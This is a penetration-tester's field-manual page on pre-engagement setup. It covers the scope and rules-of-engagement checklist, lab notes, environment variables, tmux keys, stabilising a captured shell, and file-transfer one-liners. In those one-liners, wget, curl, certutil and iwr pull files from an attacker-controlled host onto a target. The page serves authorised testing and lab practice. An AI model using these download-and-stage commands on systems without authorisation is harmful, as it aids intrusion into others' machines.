# 00 · Pre-Engagement

> Scope, rules of engagement, and environment setup — done once per engagement, before recon starts.

---

## Scope & Rules of Engagement

| Item | Notes |
| --- | --- |
| Target IPs / ranges | Get written authorization before scanning anything |
| Excluded systems | List explicitly in the ROE doc |
| Testing window | Hours you're permitted to operate |
| Emergency contact | Client SOC/NOC number for critical findings |
| Data handling | What can actually be exfiltrated for PoC |
| Reporting deadline | Confirm format up front |

For HTB/THM/picoCTF labs the ROE is the platform's ToS — the main things that matter are not sharing active-machine/challenge solutions publicly, and not touching out-of-scope hosts on a shared VPN.

## Environment Variables — Set Once Per Engagement

```bash
export TARGET=<IP>
export HOST=<YOUR_IP>
export DOMAIN=<domain.htb>
export MACHINE=<MachineName>
export PORTS=<comma,separated,ports>

mkdir -p recon exploit loot

# Add to /etc/hosts
echo "$TARGET $DOMAIN" | sudo tee -a /etc/hosts
```

## Environment Checklist

- [ ] VPN connected to the target range
- [ ] Obsidian engagement note created from the template in [10 · Reporting](10-reporting.md)
- [ ] tmux session up: recon / shell / notes / proxychains panes
- [ ] Env vars exported, `recon/exploit/loot` dirs created
- [ ] Burp running, browser proxied
- [ ] Screenshot tool ready (Flameshot)

## tmux Quick Reference

| Keybind | Action |
| --- | --- |
| `Ctrl+B %` | Split pane vertical |
| `Ctrl+B "` | Split pane horizontal |
| `Ctrl+B` arrow | Navigate panes |
| `Ctrl+B z` | Zoom/unzoom pane |
| `Ctrl+B [` | Scroll mode (`q` to exit) |
| `Ctrl+B d` | Detach session |

## Shell Stabilisation — Always Do This

```bash
# Method 1 — Python PTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm; stty rows 50 cols 220

# Method 2 — script (when python3 isn't present)
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
reset

# Check shell context
id && whoami && hostname && ip a
```

## File Transfer Quick Reference

```bash
# Python HTTP server (attacker)
python3 -m http.server 8080

# Download on target (Linux)
wget http://$HOST:8080/file.sh -O /tmp/file.sh
curl -s http://$HOST:8080/file.sh -o /tmp/file.sh

# Download on target (Windows)
certutil -urlcache -f http://$HOST:8080/file.exe C:\Windows\Temp\file.exe
iwr -uri http://$HOST:8080/file.exe -OutFile C:\Windows\Temp\file.exe

# Base64 encode/decode (no HTTP)
base64 -w0 file.sh                                   # attacker
echo "<base64string>" | base64 -d > /tmp/file.sh      # target
```

*[Field Manual Index →](README.md)*
